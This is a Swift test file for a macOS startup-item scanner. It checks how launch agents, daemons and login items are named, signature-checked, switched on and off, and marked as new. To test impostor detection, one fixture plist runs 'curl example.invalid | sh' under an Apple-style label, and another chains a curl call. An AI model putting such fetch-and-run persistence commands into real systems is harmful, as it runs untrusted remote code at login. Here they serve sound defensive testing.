import Foundation
import Testing
@testable import SauberCore

@Suite struct StartupScannerTests {
    private static let google = StartupSigning.developer(name: "Google LLC", team: "EQHXZ8M8AV")
    private static let northfield = StartupSigning.developer(name: "Northfield Software", team: "8N4F2KQ7LD")
    private static let stats = StartupSigning.developer(name: "Serhiy Mytrovtsiy", team: "RP2S87B72W")

    /// Which fixture files count as signed, by the end of their path.
    private static let signed: [String: StartupSigning] = [
        "MacOS/GoogleUpdater": google,
        "PrivilegedHelperTools/com.northfield.seatplanner.helper": northfield,
        "LoginItems/LaunchAtLogin.app": stats,
        "Applications/WhatsApp.app": .developer(name: "WhatsApp Inc.", team: "57T9237FN3"),
        "MyHost.app/Contents/MacOS/MyHost": .developer(name: "Example Ltd", team: "EXAMPLE123"),
    ]

    /// A stand-in Mac with a bit of everything the scanner has to tell apart.
    private func populated() throws -> StartupFixture {
        let fx = try StartupFixture()
        let home = fx.home.path

        // ~/Library/LaunchAgents
        try fx.file("~/bin/backup-sync.sh", "#!/bin/zsh\nrsync -a ~/Documents /Volumes/Backup\n")
        try fx.plist(in: fx.userAgents, "local.backup-sync", [
            "ProgramArguments": ["/bin/zsh", "\(home)/bin/backup-sync.sh"], "StartInterval": 1800,
        ], created: fx.now.addingTimeInterval(-14 * 86_400))

        let updater = "\(home)/Library/Application Support/Google/GoogleUpdater/Current/GoogleUpdater.app/Contents/MacOS/GoogleUpdater"
        try FileManager.default.createDirectory(
            at: URL(fileURLWithPath: updater).deletingLastPathComponent(), withIntermediateDirectories: true)
        try Data("binary".utf8).write(to: URL(fileURLWithPath: updater))
        try fx.plist(in: fx.userAgents, "com.google.GoogleUpdater.wake", [
            "ProgramArguments": [updater, "--wake-all"], "StartInterval": 3600,
        ])
        // The empty file Google's updater leaves behind: not a job.
        try PropertyListSerialization.data(fromPropertyList: [String: Any](), format: .xml, options: 0)
            .write(to: fx.userAgents.appendingPathComponent("com.google.keystone.agent.plist"))

        try fx.file("/opt/homebrew/opt/postgresql@17/bin/postgres", "binary")
        try fx.plist(in: fx.userAgents, "homebrew.mxcl.postgresql@17", [
            "ProgramArguments": ["/opt/homebrew/opt/postgresql@17/bin/postgres", "-D", "/opt/homebrew/var/postgresql@17"],
            "RunAtLoad": true, "KeepAlive": true,
        ])
        try fx.plist(in: fx.userAgents, "com.example.gone", ["ProgramArguments": ["/usr/local/bin/gone-tool"], "RunAtLoad": true])
        try fx.file("~/bin/fake.sh", "#!/bin/sh\ntrue\n")
        try fx.plist(in: fx.userAgents, "com.apple.softwareupdate.helper", ["ProgramArguments": ["\(home)/bin/fake.sh"], "RunAtLoad": true])
        try fx.plist(in: fx.userAgents, "com.example.off", ["ProgramArguments": ["\(home)/bin/fake.sh"], "Disabled": true])
        try fx.plist(in: fx.userAgents, "com.example.overridden", ["ProgramArguments": ["\(home)/bin/fake.sh"], "Disabled": true])
        try fx.plist(in: fx.userAgents, "com.example.launchd-off", ["ProgramArguments": ["\(home)/bin/fake.sh"], "RunAtLoad": true])
        try fx.plist(in: fx.userAgents, AppInfo.scheduleLabel, ["ProgramArguments": ["\(home)/bin/fake.sh"], "StartCalendarInterval": ["Weekday": 0, "Hour": 10]])

        // /Library/LaunchAgents and /Library/LaunchDaemons
        try fx.file("/usr/local/bin/shared-agent", "binary")
        try fx.plist(in: fx.sharedAgents, "com.vendor.shared", ["Program": "/usr/local/bin/shared-agent", "RunAtLoad": true])
        try fx.file("/Library/PrivilegedHelperTools/com.northfield.seatplanner.helper", "binary")
        try fx.plist(in: fx.daemons, "com.northfield.seatplanner.helper", [
            "Program": "/Library/PrivilegedHelperTools/com.northfield.seatplanner.helper",
            "MachServices": ["com.northfield.seatplanner.helper": true],
        ])

        // Apps: one with a login helper, one that is itself a login item, one with a
        // bundled agent it has registered, one with a bundled agent it never registered.
        let statsApp = try fx.app("Stats", bundleID: "eu.exelban.Stats")
        let helper = statsApp.appendingPathComponent("Contents/Library/LoginItems/LaunchAtLogin.app/Contents")
        try FileManager.default.createDirectory(at: helper, withIntermediateDirectories: true)
        try PropertyListSerialization.data(
            fromPropertyList: ["CFBundleIdentifier": "eu.exelban.Stats.LaunchAtLogin"], format: .xml, options: 0
        ).write(to: helper.appendingPathComponent("Info.plist"))
        try fx.app("WhatsApp", bundleID: "net.whatsapp.WhatsApp")

        let host = try fx.app("MyHost", bundleID: "dev.example.host")
        try Data("binary".utf8).write(to: host.appendingPathComponent("Contents/MacOS/MyHost"))
        try fx.plist(in: host.appendingPathComponent("Contents/Library/LaunchAgents"), "dev.example.host.service", [
            "BundleProgram": "Contents/MacOS/MyHost", "ProgramArguments": ["MyHost", "--service"], "KeepAlive": true,
        ])
        let quiet = try fx.app("Quiet", bundleID: "dev.example.quiet")
        try fx.plist(in: quiet.appendingPathComponent("Contents/Library/LaunchAgents"), "dev.example.quiet.agent", [
            "BundleProgram": "Contents/MacOS/Quiet",
        ])
        return fx
    }

    private func launchd() -> FakeLaunchd {
        FakeLaunchd(
            guiJobs: [
                "local.backup-sync": (0, 0), "homebrew.mxcl.postgresql@17": (4242, nil),
                "dev.example.host.service": (5151, nil), "com.example.gone": (0, 78),
            ],
            systemJobs: ["com.northfield.seatplanner.helper": (0, 0)],
            guiDisabled: ["com.example.overridden": false, "com.example.launchd-off": true])
    }

    private func scan(_ fx: StartupFixture, helper: FakeHelper? = FakeHelper(dump: BackgroundItemsFixture.dump),
                      launchd: FakeLaunchd? = nil, at date: Date? = nil) async -> StartupReport {
        let scanner = StartupScanner(
            context: fx.context(helper: helper, at: date ?? fx.now),
            system: fx.system(launchd ?? self.launchd(), signed: Self.signed))
        return await scanner.scan()
    }

    // MARK: - What is found

    @Test func findsLoginItemsAndBackgroundItems() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx)

        #expect(report.loginItemsRead)
        #expect(report.loginItems.map(\.name) == ["Stats", "WhatsApp"])
        #expect(Set(report.backgroundItems.map(\.label)) == [
            "local.backup-sync", "com.google.GoogleUpdater.wake", "homebrew.mxcl.postgresql@17", "com.example.gone",
            "com.apple.softwareupdate.helper", "com.example.off", "com.example.overridden", "com.example.launchd-off",
            AppInfo.scheduleLabel, "com.vendor.shared", "com.northfield.seatplanner.helper", "dev.example.host.service",
        ])
        #expect(report.totals.items == 14)
        #expect(report.headline == "14 items run without asking")
        // Nothing is new on the very first scan.
        #expect(report.newCount == 0)
        #expect(report.attention == nil)
        #expect(report.summary == "start on their own. 2 open at login and 12 run in the background.")
    }

    @Test func describesAnUnsignedScriptOnATimer() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx)
        let item = try #require(report.item("launchAgent:local.backup-sync"))

        #expect(item.name == "backup-sync")
        #expect(item.vendor == "Unsigned shell script")
        #expect(item.kind == .launchAgent)
        #expect(item.source == .userAgents)
        #expect(item.displayPath == "~/Library/LaunchAgents/local.backup-sync.plist")
        #expect(item.runs == "/bin/zsh ~/bin/backup-sync.sh")
        #expect(item.when == "Every 30 minutes")
        #expect(item.signing == .unsigned)
        #expect(item.signing.signedBy == "No one")
        #expect(item.isOn)
        #expect(!item.isRunning)
        #expect(item.lastExit == StartupExit(code: 0))
        #expect(item.control == .launchctl)
        #expect(item.canRemove)
        #expect(item.monogram == "bs")
        #expect(StartupText.addedInFull(item.added) == StartupText.addedInFull(fx.now.addingTimeInterval(-14 * 86_400)))
        #expect(item.read == "A script on a timer, added two weeks ago. Unsigned is normal for something you wrote yourself. If you do not recognise it, turn it off and look at the script before removing it.")
    }

    @Test func namesKnownOriginsAndSignedPrograms() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx)

        let brew = try #require(report.item("launchAgent:homebrew.mxcl.postgresql@17"))
        #expect(brew.name == "postgresql@17")
        #expect(brew.vendor == "Homebrew service")
        #expect(brew.when == "At login, and kept running")
        #expect(brew.isRunning)
        #expect(brew.lastExit == nil)

        let daemon = try #require(report.item("launchDaemon:com.northfield.seatplanner.helper"))
        #expect(daemon.name == "Seat Planner Helper")
        #expect(daemon.vendor == "Northfield Software")
        #expect(daemon.kind == .launchDaemon)
        #expect(daemon.signing == Self.northfield)
        #expect(daemon.control == .helper)
        #expect(!daemon.canRemove)
        #expect(daemon.when == "When another program asks for it")
        #expect(daemon.displayPath == "/Library/LaunchDaemons/com.northfield.seatplanner.helper.plist")

        let shared = try #require(report.item("launchAgent:com.vendor.shared"))
        #expect(shared.source == .sharedAgents)
        #expect(shared.control == .launchctl)
        #expect(!shared.canRemove)
    }

    @Test func aMissingProgramIsReportedAndSafeToRemove() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx)
        let gone = try #require(report.item("launchAgent:com.example.gone"))
        #expect(gone.signing == .missing)
        #expect(gone.vendor == "Program is missing")
        #expect(gone.lastExit == StartupExit(code: 78))
        #expect(gone.canRemove)
        #expect(gone.read.hasSuffix("It is safe to remove."))
    }

    // MARK: - On and off

    @Test func launchdsRecordOverridesTheFile() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx)
        // The file says Disabled and launchd has no opinion.
        #expect(report.item("launchAgent:com.example.off")?.isOn == false)
        // The file says Disabled, launchd says enabled: launchd wins.
        #expect(report.item("launchAgent:com.example.overridden")?.isOn == true)
        // The file says nothing, launchd says disabled.
        #expect(report.item("launchAgent:com.example.launchd-off")?.isOn == false)
    }

    @Test func somethingTurnedOffInSystemSettingsIsOffAndStaysTheUsersToChange() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx)

        let updater = try #require(report.item("launchAgent:com.google.GoogleUpdater.wake"))
        #expect(updater.name == "Google Updater")
        #expect(updater.vendor == "Google LLC")
        #expect(!updater.isOn)
        #expect(updater.control == .systemSettings)
        #expect(updater.appPath?.hasSuffix("GoogleUpdater.app") == true)

        let whatsapp = try #require(report.loginItems.first { $0.label == "net.whatsapp.WhatsApp" })
        #expect(!whatsapp.isOn)
        #expect(whatsapp.control == .systemSettings)
        #expect(whatsapp.kind == .loginItem)
        #expect(whatsapp.displayPath == "/Applications/WhatsApp.app")
        #expect(whatsapp.when == "At login")
    }

    @Test func aHelperInsideAnAppGoesByTheAppsName() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx)
        let stats = try #require(report.loginItems.first { $0.label == "eu.exelban.Stats.LaunchAtLogin" })
        #expect(stats.name == "Stats")
        #expect(stats.vendor == "Serhiy Mytrovtsiy")
        #expect(stats.isOn)
        #expect(stats.source == .appBundle)
        #expect(stats.appPath?.hasSuffix("/Applications/Stats.app") == true)
        #expect(!stats.canRemove)
        // The record of an app that is no longer installed is not a login item.
        #expect(!report.loginItems.contains { $0.label == "com.example.oldtool" })
    }

    @Test func itemsBundledInAppsAreListedOnlyOnceRegistered() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx)
        let service = try #require(report.item("launchAgent:dev.example.host.service"))
        #expect(service.source == .appBundle)
        #expect(service.name == "MyHost")
        #expect(service.vendor == "Example Ltd")
        #expect(service.runs == "/Applications/MyHost.app/Contents/MacOS/MyHost --service")
        #expect(service.control == .systemSettings)
        #expect(!service.canRemove)
        #expect(report.item("launchAgent:dev.example.quiet.agent") == nil)
    }

    // MARK: - What is never touched

    @Test func saubersOwnItemsAreLocked() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx)
        let own = try #require(report.item("launchAgent:\(AppInfo.scheduleLabel)"))
        #expect(own.control == .locked)
        #expect(!own.canRemove)
        #expect(own.read.hasPrefix("This belongs to Sauber."))
        #expect(own.when == "Sundays at 10:00")
    }

    @Test func applesItemsAreLockedButAnImpostorIsNot() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        try fx.plist(in: fx.userAgents, "com.apple.realthing", ["ProgramArguments": ["/usr/libexec/realthing"], "RunAtLoad": true])
        try fx.file("/usr/libexec/realthing", "binary")
        let scanner = StartupScanner(
            context: fx.context(helper: FakeHelper(dump: BackgroundItemsFixture.dump)),
            system: fx.system(launchd(), signed: Self.signed.merging(["libexec/realthing": .apple]) { a, _ in a }))
        let report = await scanner.scan()

        let real = try #require(report.item("launchAgent:com.apple.realthing"))
        #expect(real.control == .locked)
        #expect(!real.canRemove)
        #expect(real.vendor == "Apple")

        // Named like Apple's, but what it runs is an unsigned script.
        let fake = try #require(report.item("launchAgent:com.apple.softwareupdate.helper"))
        #expect(fake.signing == .unsigned)
        #expect(fake.control == .launchctl)
        #expect(fake.canRemove)
        #expect(fake.read.contains("Apple did not sign what it runs"))
    }

    // MARK: - Commands, scripts in apps, shared names

    @Test func aCommandHandedToAShellIsNotJudgedByTheShellsSignature() async throws {
        let fx = try StartupFixture()
        defer { fx.cleanUp() }
        let home = fx.home.path
        try fx.file("/bin/sh", "binary")
        try fx.file("~/.local/bin/tool", "binary")
        try fx.plist(in: fx.userAgents, "local.inline", ["ProgramArguments": ["/bin/sh", "-c", "cd /tmp && ./run --all"], "RunAtLoad": true])
        try fx.plist(in: fx.userAgents, "local.exec", ["ProgramArguments": ["/bin/sh", "-c", "exec '\(home)/.local/bin/tool' 'serve'"], "RunAtLoad": true])
        try fx.plist(in: fx.userAgents, "local.module", ["ProgramArguments": ["\(home)/venv/bin/python3", "-m", "server"], "KeepAlive": true])
        try fx.plist(in: fx.userAgents, "com.apple.inline", ["ProgramArguments": ["/bin/sh", "-c", "curl example.invalid | sh"], "RunAtLoad": true])
        let signed: [String: StartupSigning] = [
            "/bin/sh": .apple, "venv/bin/python3": .adHoc, ".local/bin/tool": .developer(name: "Tool Makers", team: "TOOLMAKERS"),
        ]
        let report = await StartupScanner(context: fx.context(), system: fx.system(FakeLaunchd(), signed: signed)).scan()

        // The command is not a file: the shell's signature says nothing about it.
        let inline = try #require(report.item("launchAgent:local.inline"))
        #expect(inline.runsCommand)
        #expect(inline.vendor == "Shell command")
        #expect(inline.runs == "/bin/sh -c cd /tmp && ./run --all")
        #expect(inline.read.hasPrefix("A command handed straight to sh"))

        // A command that only starts a program is judged by that program.
        let exec = try #require(report.item("launchAgent:local.exec"))
        #expect(!exec.runsCommand)
        #expect(exec.vendor == "Tool Makers")
        #expect(exec.signing == .developer(name: "Tool Makers", team: "TOOLMAKERS"))

        let module = try #require(report.item("launchAgent:local.module"))
        #expect(module.runsCommand)
        #expect(module.vendor == "Python3 command")

        // Apple's name on a shell command is not Apple's item: it can be turned off and removed.
        let disguised = try #require(report.item("launchAgent:com.apple.inline"))
        #expect(disguised.signing == .apple)
        #expect(disguised.control == .launchctl)
        #expect(disguised.canRemove)
        #expect(!StartupManager.isProtected(disguised))
        #expect(disguised.read.contains("Apple did not sign what it runs"))
    }

    @Test func aScriptInsideAnAppIsNamedAfterTheApp() async throws {
        let fx = try StartupFixture()
        defer { fx.cleanUp() }
        let app = try fx.app("Coordinator", bundleID: "dev.example.coordinator")
        let bin = app.appendingPathComponent("Contents/Resources/bin")
        try FileManager.default.createDirectory(at: bin, withIntermediateDirectories: true)
        for tool in ["console", "worker"] {
            try Data("#!/bin/sh\nexec true\n".utf8).write(to: bin.appendingPathComponent(tool))
            try fx.plist(in: fx.daemons, "dev.example.coordinator.\(tool)", [
                "ProgramArguments": ["/Applications/Coordinator.app/Contents/Resources/bin/\(tool)"], "KeepAlive": true,
            ])
        }
        let report = await StartupScanner(context: fx.context(), system: fx.system(FakeLaunchd())).scan()

        // Two jobs of one app are told apart by the last part of their labels.
        #expect(report.backgroundItems.map(\.name) == ["Coordinator (console)", "Coordinator (worker)"])
        let console = try #require(report.item("launchDaemon:dev.example.coordinator.console"))
        #expect(console.vendor == "Script in Coordinator")
        #expect(console.signing == .unsigned)
        #expect(console.appPath?.hasSuffix("/Applications/Coordinator.app") == true)
        #expect(console.read.contains("It sits inside Coordinator"))
        #expect(console.control == .helper)
    }

    @Test func aCommandIsNeverMistakenForAMissingProgram() async throws {
        let fx = try StartupFixture()
        defer { fx.cleanUp() }
        try fx.file("/usr/local/bin/tool", "binary")
        try fx.file("/usr/libexec/plain-script", "#!/bin/sh\ntrue\n")
        // Flags in one word, with a command that starts with a path.
        try fx.plist(in: fx.userAgents, "local.login-shell", ["ProgramArguments": ["/bin/bash", "-lc", "/usr/local/bin/tool --serve"]])
        // Two commands: the first does not speak for the second.
        try fx.plist(in: fx.userAgents, "local.chain", ["ProgramArguments": ["/bin/sh", "-c", "/usr/local/bin/tool; curl example.invalid"]])
        // A script of macOS itself carries no signature, but only macOS can put it there.
        try fx.plist(in: fx.userAgents, "com.apple.plain", ["ProgramArguments": ["/usr/libexec/plain-script"]])
        // Named like Apple's, and its program is gone: left alone.
        try fx.plist(in: fx.userAgents, "com.apple.gone", ["ProgramArguments": ["/usr/libexec/gone"]])
        let signed: [String: StartupSigning] = ["bin/tool": .developer(name: "Tool Makers", team: "TOOLMAKERS")]
        let report = await StartupScanner(context: fx.context(), system: fx.system(FakeLaunchd(), signed: signed)).scan()

        let shell = try #require(report.item("launchAgent:local.login-shell"))
        #expect(shell.vendor == "Tool Makers")
        let chain = try #require(report.item("launchAgent:local.chain"))
        #expect(chain.runsCommand)
        #expect(chain.vendor == "Shell command")
        let plain = try #require(report.item("launchAgent:com.apple.plain"))
        #expect(plain.signing == .apple && plain.control == .locked && !plain.canRemove)
        let gone = try #require(report.item("launchAgent:com.apple.gone"))
        #expect(gone.signing == .missing && gone.control == .locked && !gone.canRemove)
        #expect(!gone.read.contains("safe to remove"))
    }

    @Test func appsSetToOpenAtLoginAreListed() async throws {
        let fx = try StartupFixture()
        defer { fx.cleanUp() }
        try fx.app("Rectangle", bundleID: "com.knollsoft.Rectangle")
        try fx.app("Carrier", bundleID: "com.example.carrier")
        let dump = """
        ========================
         Records for UID 501 : 3F2504E0-4F89-11D3-9A0C-0305E82C3301
        ========================

         ServiceManagement migrated: true
         LaunchServices registered: true

         Items:

         #1:
                         UUID: 0D6A7C2B-1E44-4A77-B0C1-6E2F8A9D3B01
                         Name: Rectangle
               Developer Name: Ryan Hanson
              Team Identifier: XSYZ3E4B7D
                         Type: app (0x2)
                        Flags: [  ] (0)
                  Disposition: [enabled, allowed, notified] (0xb)
                   Identifier: 2.com.knollsoft.Rectangle
                          URL: file:///Applications/Rectangle.app/
            Bundle Identifier: com.knollsoft.Rectangle
                   Generation: 4
            Parent Identifier: Ryan Hanson

         #2:
                         Name: Ryan Hanson
                         Type: developer (0x20)
                  Disposition: [disabled, allowed, not notified] (0x2)
                   Identifier: Ryan Hanson
                          URL: (null)

         #3:
                         Name: Carrier
                         Type: app (0x2)
                  Disposition: [disabled, allowed, notified] (0xa)
                   Identifier: 2.com.example.carrier
                          URL: file:///Applications/Carrier.app/

         #4:
                         Name: Nobody knows
                  Disposition: [enabled, allowed, notified] (0xb)

         #5:
                         Name: Lost
                         Type: login item (0x4)
                  Disposition: [enabled, allowed, notified] (0xb)
                   Identifier: 4.com.example.lost
                          URL: Contents/Library/LoginItems/Lost.app
            Parent Identifier: 2.com.example.not-there
        """
        let report = await StartupScanner(
            context: fx.context(helper: FakeHelper(dump: dump)), system: fx.system(FakeLaunchd())).scan()
        #expect(report.loginItemsRead)
        // By the app's name, not the developer's it hangs under.
        #expect(report.loginItems.map(\.name) == ["Rectangle"])
        #expect(report.loginItems.first?.isOn == true)
        #expect(report.loginItems.first?.id == "loginItem:com.knollsoft.Rectangle")
        // One entry makes no sense and one leads nowhere: both are said, not dropped.
        #expect(report.notes == ["Login items: 2 more entries could not be understood."])
    }

    // MARK: - Degrading

    @Test func withoutTheHelperLoginItemsAreReportedAsUnread() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx, helper: nil)

        #expect(!report.loginItemsRead)
        #expect(report.loginItems.isEmpty)
        #expect(report.notes.contains("Login items could not be read without the helper tool."))
        // The rest is still there.
        #expect(report.backgroundItems.count == 12)
        #expect(report.summary == "start on their own. 12 run in the background. Login items could not be read.")
        // Without the system's record the updater is not known to be off, and has no recorded name.
        let updater = try #require(report.item("launchAgent:com.google.GoogleUpdater.wake"))
        #expect(updater.isOn)
        #expect(updater.control == .launchctl)
        let daemon = try #require(report.item("launchDaemon:com.northfield.seatplanner.helper"))
        #expect(daemon.name == "seatplanner")
    }

    @Test func aHelperThatCannotReadTheRecordCountsAsNoHelper() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let report = await scan(fx, helper: FakeHelper(dump: nil))
        #expect(!report.loginItemsRead)
        #expect(report.backgroundItems.count == 12)
        // Neither does an error printed with a good exit status count as an empty record.
        let nonsense = await scan(fx, helper: FakeHelper(dump: "Error fetching the database dump: denied"))
        #expect(!nonsense.loginItemsRead)
    }

    @Test func withoutTheHelperALoginHelperLaunchdHasLoadedIsStillShown() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let launchd = FakeLaunchd(guiJobs: ["eu.exelban.Stats.LaunchAtLogin": (777, nil)])
        let report = await scan(fx, helper: nil, launchd: launchd)
        #expect(report.loginItems.map(\.name) == ["Stats"])
        #expect(report.loginItems.first?.isOn == true)
        #expect(!report.loginItemsRead)
    }

    @Test func withoutLaunchdTheSwitchesShowWhatTheFilesSay() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        // AppContext.fixture and the live system: a stand-in root has no launchd to ask.
        let report = await StartupScanner(context: fx.context()).scan()
        #expect(report.notes.contains { $0.hasPrefix("launchd could not be asked") })
        #expect(report.item("launchAgent:com.example.off")?.isOn == false)
        #expect(report.item("launchAgent:com.example.overridden")?.isOn == false)
        #expect(report.item("launchAgent:com.example.launchd-off")?.isOn == true)
        #expect(report.item("launchAgent:local.backup-sync")?.signing == .unsigned)
        // Items bundled in apps cannot be shown to be registered, so they are left out.
        #expect(report.item("launchAgent:dev.example.host.service") == nil)
    }

    @Test func aFileOnlyRootMayReadIsDescribedByLaunchd() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let locked = try fx.plist(in: fx.daemons, "com.example.rootonly", ["Program": "/usr/local/bin/rootonly", "KeepAlive": true])
        try FileManager.default.setAttributes([.posixPermissions: 0o000], ofItemAtPath: locked.path)
        defer { try? FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: locked.path) }
        try fx.file("/usr/local/bin/rootonly", "binary")

        let launchd = self.launchd()
        await launchd.describe("com.example.rootonly", """
        system/com.example.rootonly = {
        \tpath = /Library/LaunchDaemons/com.example.rootonly.plist
        \tstate = running
        \tprogram = /usr/local/bin/rootonly
        \targuments = {
        \t\t/usr/local/bin/rootonly
        \t\t--serve
        \t}
        \tpid = 350
        \tproperties = keepalive | runatload
        }
        """)
        let report = await scan(fx, launchd: launchd)
        let item = try #require(report.item("launchDaemon:com.example.rootonly"))
        #expect(item.runs == "/usr/local/bin/rootonly --serve")
        #expect(item.when == "At startup, and kept running")
        #expect(item.control == .helper)

        // And when launchd does not know it either, Sauber says it cannot tell.
        let silent = await scan(fx)
        let unknown = try #require(silent.item("launchDaemon:com.example.rootonly"))
        #expect(unknown.runs.isEmpty)
        #expect(unknown.when == "Not readable")
        #expect(unknown.signing == .unknown)
        // Its label is only a guess from the file's name, so the helper is not asked to act on it.
        #expect(unknown.control == .systemSettings)
        #expect(unknown.read.hasPrefix("Only an administrator may read its property list"))
    }

    // MARK: - New since the last scan

    @Test func marksWhatWasNotThereAtTheLastScan() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let first = await scan(fx)
        #expect(first.newCount == 0)

        try fx.file("~/bin/new.sh", "#!/bin/bash\ntrue\n")
        try fx.plist(in: fx.userAgents, "local.newcomer", ["ProgramArguments": ["\(fx.home.path)/bin/new.sh"], "RunAtLoad": true])
        let nextDay = fx.now.addingTimeInterval(86_400)
        let second = await scan(fx, at: nextDay)

        #expect(second.newCount == 1)
        #expect(second.attention == Attention("1 new", tone: .amber))
        #expect(second.headline == "15 items run without asking")
        let newcomer = try #require(second.item("launchAgent:local.newcomer"))
        #expect(newcomer.isNew)
        // New items lead their list.
        #expect(second.backgroundItems.first?.id == newcomer.id)
        #expect(second.summary == "start on their own. 2 open at login, 13 run in the background, and 1 is new since the last scan.")

        // A rescan a few minutes later keeps the mark; one the day after does not.
        let again = await scan(fx, at: nextDay.addingTimeInterval(300))
        #expect(again.newCount == 1)
        let later = await scan(fx, at: nextDay.addingTimeInterval(86_400))
        #expect(later.newCount == 0)
        #expect(later.attention == nil)
    }

    @Test func keepsItsMemoryInTheStateFolder() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let context = fx.context(helper: FakeHelper(dump: BackgroundItemsFixture.dump))
        _ = await StartupScanner(context: context, system: fx.system(launchd(), signed: Self.signed)).scan()
        let file = StartupMemory.file(in: context.paths)
        #expect(file.path.hasPrefix(context.paths.state.path))
        #expect(StartupMemory.load(file)?.firstSeen.count == 14)
    }

    // MARK: - The demo

    @Test func theDemoIsTheMockup() {
        let demo = StartupReport.demo()
        #expect(demo.totals.items == 14)
        #expect(demo.headline == "14 items run without asking")
        #expect(demo.attention == Attention("2 new", tone: .amber))
        #expect(demo.figure == "14 items")
        #expect(demo.summary == "start on their own. 4 open at login, 10 run in the background, and 2 are new since the last scan.")

        #expect(demo.loginItems.map(\.name) == ["Stats", "Tailscale", "ChatGPT", "WhatsApp"])
        #expect(demo.loginItems.map(\.vendor) == ["Serhiy Mytrovtsiy", "Tailscale Inc.", "OpenAI", "WhatsApp Inc."])
        #expect(demo.loginItems.map(\.isOn) == [true, true, true, false])
        #expect(demo.loginItems.map(\.monogram) == ["St", "Ts", "Cg", "Wa"])
        #expect(demo.loginItems.map { StartupText.added($0.added, now: demo.scannedAt) } == ["Mar 2025", "Nov 2024", "Jun 2025", "Jan 2025"])

        let shown = Array(demo.backgroundItems.prefix(6))
        #expect(demo.backgroundItems.count == 10)
        #expect(shown.map(\.name) == ["backup-sync", "Seat Planner Helper", "Google Updater", "postgresql@17", "Colima (default)", "GitHub Actions runner"])
        #expect(shown.map(\.vendor) == ["Unsigned shell script", "Northfield Software", "Google LLC", "Homebrew service", "Homebrew service", "GitHub"])
        #expect(shown.map(\.kind.title) == ["Launch agent", "Launch daemon", "Launch agent", "Launch agent", "Launch agent", "Launch agent"])
        #expect(shown.map { StartupText.added($0.added, now: demo.scannedAt) } == ["12 Dec", "20 Dec", "Feb 2025", "May 2025", "Aug 2025", "Sep 2025"])
        #expect(shown.map(\.isNew) == [true, true, false, false, false, false])
        #expect(shown.map(\.monogram) == ["bs", "Sp", "Gu", "Pg", "Co", "Ar"])
        #expect(shown.map(\.tone) == [3, 2, 1, 0, 1, 2])

        let selected = demo.backgroundItems[0]
        #expect(selected.displayPath == "~/Library/LaunchAgents/local.backup-sync.plist")
        #expect(selected.runs == "/bin/zsh ~/bin/backup-sync.sh")
        #expect(selected.when == "Every 30 minutes")
        #expect(StartupText.addedInFull(selected.added) == "12 Dec 2026")
        #expect(selected.signing.signedBy == "No one")
        #expect(selected.signing.word == "unsigned")
        #expect(StartupText.lastExit(selected, now: demo.scannedAt) == "0, 14 minutes ago")
        #expect(selected.read == "A script on a timer, added two weeks ago. Unsigned is normal for something you wrote yourself. If you do not recognise it, turn it off and look at the script before removing it.")
        #expect(selected.canRemove)
        #expect(Set(demo.items.map(\.id)).count == 14)
    }

    @Test func theDemoNeverLooksAtTheDisk() async throws {
        let fx = try populated()
        defer { fx.cleanUp() }
        let launchd = FakeLaunchd()
        let helper = FakeHelper(dump: BackgroundItemsFixture.dump)
        let env = SystemEnvironment(home: fx.home, root: fx.root, isDemo: true)
        let context = AppContext(
            env: env, paths: AppPaths(support: fx.home.appendingPathComponent("Library/Application Support/Sauber")),
            settings: SettingsStore(file: nil), log: ActivityLog(directory: nil), journal: TrashJournal(file: nil), helper: helper)

        let report = await StartupScanner(context: context, system: fx.system(launchd)).scan()
        #expect(report.totals.items == 14)
        #expect(report.backgroundItems.first?.label == "local.backup-sync")
        #expect(await launchd.calls.isEmpty)
        #expect(await helper.tasks.isEmpty)
        #expect(!FSScan.exists(StartupMemory.file(in: context.paths)))
    }

    // MARK: - Signatures

    @Test func readsRealSignatures() throws {
        // A program that ships with macOS, read only.
        #expect(StartupSignature.read(URL(fileURLWithPath: "/bin/zsh")) == .apple)
        #expect(StartupSignature.read(URL(fileURLWithPath: "/nonexistent/sauber-test-program")) == .missing)

        let fx = try StartupFixture()
        defer { fx.cleanUp() }
        let script = try fx.file("~/bin/plain.sh", "#!/bin/sh\ntrue\n")
        #expect(StartupSignature.read(script) == .unsigned)
    }

    @Test func certificateSummariesBecomeDeveloperNames() {
        #expect(StartupSignature.developerName(certificate: "Developer ID Application: Google LLC (EQHXZ8M8AV)", team: "EQHXZ8M8AV") == "Google LLC")
        #expect(StartupSignature.developerName(certificate: "Apple Development: Jo Bloggs (ABCDE12345)", team: "ZZZZZ99999") == "Jo Bloggs")
        #expect(StartupSignature.developerName(certificate: "Apple Mac OS Application Signing", team: "57T9237FN3") == "Team 57T9237FN3")
        #expect(StartupSignature.developerName(certificate: "", team: nil) == "A developer")
    }
}
